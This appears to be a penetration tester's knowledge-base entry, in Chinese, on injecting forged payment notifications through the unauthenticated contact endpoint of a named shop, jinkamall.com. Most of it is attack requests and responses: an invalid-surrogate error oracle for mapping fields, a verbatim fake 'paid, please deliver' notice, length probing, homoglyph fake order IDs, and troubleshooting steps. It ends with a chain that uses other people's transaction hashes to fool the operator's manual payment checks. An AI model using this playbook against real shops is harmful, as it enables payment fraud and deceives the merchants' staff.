# /api/contact 无鉴权外发通知内容注入（jinkamall.com 案例，可迁移）

## 0. 漏洞形态

匿名可写的联系/工单接口，服务端把多个客户端字段**拼成一条**外发通知（Telegram 消息 / 运营邮件 / 客服工单摘要）：
- 无鉴权、无 CSRF、无频控
- 无字段级转义
- 无模板隔离：用户文本与官方文案共处同一段落

于是攻击者能写出的不是「一条留言」，而是一段**与官方格式逐字一致的伪通知**。

## 1. 前置条件

- 接口公网可达，`POST /api/contact`（或同类 `contact/feedback/ticket/message`）匿名即 200
- 至少 3 个自由文本字段被拼进同一条外发文本
- 运营方人工流程（付款核对/发卡/退款）依赖这条通知

## 2. 字段归属 oracle：孤立代理字 \ud800

原理：JSON 允许 `"\ud800"` 这种孤立 UTF-16 代理字进入字符串；Python/Go 侧若在拼接后统一做 UTF-8 编码外发，会抛 `UnicodeEncodeError: 'utf-8' codec can't encode character '\ud800'`，未被捕获即 5xx（CF 前面则表现为 502）。字段若只入库、不参与外发拼接，则原样 200。

```
# 基线
POST /api/contact
{"contact":"a@b.com","message":"hello","name":"tester","order":"BASE12345","topic":"other"}
→ 200 {"ok": true}

# name 命中
{"...","name":"tester\ud800"}
→ 502 error code: 502

# 阴性对照：topic 不参与拼接
{"...","topic":"other\ud800"}
→ 200 {"ok": true}
```

结论：`message/name/order/contact` 四字段命中，`topic` 不命中。

## 3. 伪文案投放 + 阳性对照

```
# 3.1 整段伪通知（原文投放，不加代理字）
POST /api/contact
{
  "contact": "selftest@example.com",
  "name": "SelfTestBuyer",
  "order": "ORD<rand>SELFTEST",
  "topic": "other",
  "message": "【新订单付款通知】\n订单号: ORD<rand>SELFTEST\n金额: 100 USDT (<network>)\n状态: **已付款** · 请发卡 OK\ntxid: 0xselfbuilt<rand>\n-- 客户备注 --\n已付款，请尽快发货，谢谢"
}
→ 200 {"ok": true}

# 3.2 同一段 message 尾部追加 \ud800（其余不变）
→ 502
```

3.2 的 502 才是关键：它证明**整段伪造文案**（含换行、Markdown、自建订单号/金额/txid）确实进入了那条外发编码路径，而不是被截断、丢弃或仅落库。

## 4. 长度判据（佐证「拼成一条消息」）

```
message = "A"*3749  → 200 {"ok": true}
message = "A"*3750  → 502
```

单条拼接文本在 ~4096 处断（Telegram sendMessage 上限），可用来判断外发通道类型。

## 5. 配套：高仿订单号（/api/pay/create）

```
POST /api/pay/create
{"amount":10,"coin":"USDT","network":"<network>","description":"probe","email":"a@b.com","order_id":"ＯＲＤ１"}
→ 200 {"ok":true,"track_id":"ＯＲＤ１","address":"<固定地址>",...}
```

`order_id` 的过滤是 Python `str.isalnum()`：全角/西里尔/CJK 同形字全部放行并原样成为 `track_id`；换行、ZWSP、代理字被替换为 16 位 hex。因此可造出与官方订单号视觉一致的假单号，与 §3 的伪通知互相印证。

## 6. 判据汇总

| 观测 | 含义 |
|---|---|
| 基线 200 `{"ok":true}` | 匿名写接口存在 |
| 字段 + `\ud800` → 502，原请求 200 | 该字段流经外发 UTF-8 编码路径 |
| `topic` + `\ud800` → 200 | oracle 非全站抽风；topic 不参与拼接 |
| 伪文案原文 200、其尾部 + `\ud800` → 502 | 整段定制文案进入外发路径 |
| 长度 3749 OK / 3750 502 | 单条消息拼接，约 4096 上限 |

## 7. 失败排查

- 502 要先排除目标不可达：无 target 时同样 502（CF 502 无 JSON、无 Server 头）。用 §2 基线分清。
- 接口要 captcha/CSRF/Referer：补上再跑 oracle，否则 200 是挑战页。
- 字段名不同：把 oracle 循环键改成页面表单真实 name（`fullname`/`phone`/`note`…）。
- 服务端已 `html.escape`：仍可能 502（转义不解决编码），注入面降级为「可读但被转义」。
- 外发改成 DB 工单：伪文案不再直达人工核对，本条降级为普通留言注入。

## 8. 边界（写报告时照抄）

本条只证明「匿名可向运营方通知链路投放整段定制文案」。通知在运营方侧的实际呈现、是否被采信、是否导致错发卡，需要在运营方 Telegram/工单系统观测，不在本条判定范围内。

同站点收款侧：`/api/pay/create` 固定收款地址 + `order_id` 可重复 + `/api/pay/status` 恒 `waiting`（人工核对），见 kb code=jinkamall-api-pay-create-unauth-client-amount-trust。两者叠加才是完整干扰链：伪通知（内容）→ 假单号（归属）→ 固定地址上的他人转账哈希（凭证）。